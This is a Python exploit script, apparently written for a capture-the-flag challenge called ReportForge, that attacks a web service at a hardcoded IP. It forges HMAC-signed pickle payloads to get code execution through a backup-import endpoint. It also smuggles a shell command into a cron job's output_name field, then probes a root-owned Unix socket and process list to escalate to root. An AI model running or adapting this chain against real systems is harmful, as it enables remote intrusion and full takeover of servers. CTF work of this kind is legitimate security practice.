#!/usr/bin/env python3
"""ReportForge flag2: analyst RCE -> probe root reportd.sock -> root."""
import subprocess, os, pickle, base64, hmac, hashlib, time, re

B = "http://3.111.13.29:37243"
J = "/tmp/rf7.jar"
KEY = b"c8e1f4a29b7d6035a2e9b7d6c1f4a8e3d9c2f7a4e1b8d6035c2a9e7f4b1d60358"

def sh(args, out=None):
    cmd = ["curl", "-s", "-m", "40", "-b", J, "-c", J] + args
    if out:
        cmd += ["-o", out, "-w", "%{http_code}"]
    return subprocess.run(cmd, capture_output=True).stdout.decode(errors="replace").strip()

def payload(expr, path):
    class E:
        def __reduce__(self):
            return (eval, (expr,))
    raw = pickle.dumps(E())
    sig = hmac.new(KEY, raw, hashlib.sha256).hexdigest()
    open(path + ".bin", "wb").write((sig + "." + base64.b64encode(raw).decode()).encode())
    return path + ".bin"

if os.path.exists(J):
    os.unlink(J)
print("login:", sh(["-X", "POST", "-d", "username=zztest1&password=zztest1", f"{B}/login"], "/tmp/lg7"))

PROBE = r'''#!/bin/sh
OUT=/var/spool/reportforge/sock.out
{
echo "== ID"; id
echo "== SOCK"; ls -la /run/reportd.sock
echo "== PS"; ps aux 2>/dev/null | head -30
echo "== PROC1"; cat /proc/1/cmdline 2>/dev/null | tr '\0' ' '; echo
echo "== REPORTD PROC"; for p in /proc/[0-9]*; do c=$(tr '\0' ' ' < $p/cmdline 2>/dev/null); case "$c" in *reportd*) echo "$p: $c";; esac; done
echo "== STRINGS REPORTD"; for p in /proc/[0-9]*; do c=$(tr '\0' ' ' < $p/cmdline 2>/dev/null); case "$c" in *reportd*) exe=$(readlink -f $p/exe); echo "exe=$exe"; ls -la "$exe";; esac; done
echo "== SOCK TESTS"
python3 - <<'PY'
import socket
tests=[b"hello\n", b"GET /tmp/zz\n", b"read /root/root.txt\n", b"WRITE /tmp/zz AAA\n"]
for t in tests:
    try:
        s=socket.socket(socket.AF_UNIX); s.settimeout(3); s.connect('/run/reportd.sock'); s.sendall(t)
        try: r=s.recv(4096)
        except Exception as e: r=('recv '+str(e)).encode()
        print(repr(t),'=>',repr(r))
    except Exception as e:
        print(repr(t),'CONN FAIL',e)
PY
echo "== REPORTD LS"
ls -la /opt/reportforge/bin/ /usr/local/bin/ /srv 2>&1
} > $OUT 2>&1
chmod 666 $OUT
'''

JOB = "report_id: 1\noutput_name: q; sh /var/spool/reportforge/sp.sh > /var/spool/reportforge/sock.out 2>&1; #\n"

expr = ("{'title':'sp','body':(__import__('builtins').open('/var/spool/reportforge/sp.sh','w').write(%r),"
        "__import__('builtins').open('/var/spool/reportforge/sp.job','w').write(%r),'ok')[2],'tags':''}") % (PROBE, JOB)
p = payload(expr, "/tmp/w7")
print("stage1:", sh(["-X", "POST", "-F", f"backup=@{p}", f"{B}/report/import"], "/tmp/i7a"))
print("waiting 75s for cron...")
time.sleep(75)

expr2 = ("{'title':'spread','body':(__import__('builtins').open('/var/spool/reportforge/sock.out').read()"
         " if __import__('os').path.exists('/var/spool/reportforge/sock.out') else 'MISSING'),'tags':''}")
p2 = payload(expr2, "/tmp/r7")
print("stage2:", sh(["-X", "POST", "-F", f"backup=@{p2}", f"{B}/report/import"], "/tmp/i7b"))
sh([f"{B}/"], "/tmp/d7")
d = open("/tmp/d7", "rb").read().decode("utf-8", "replace")
links = re.findall(r'href="/report/(\d+)"[^>]*>\s*([^<]{0,12})', d)
print("reports:", links[:6])
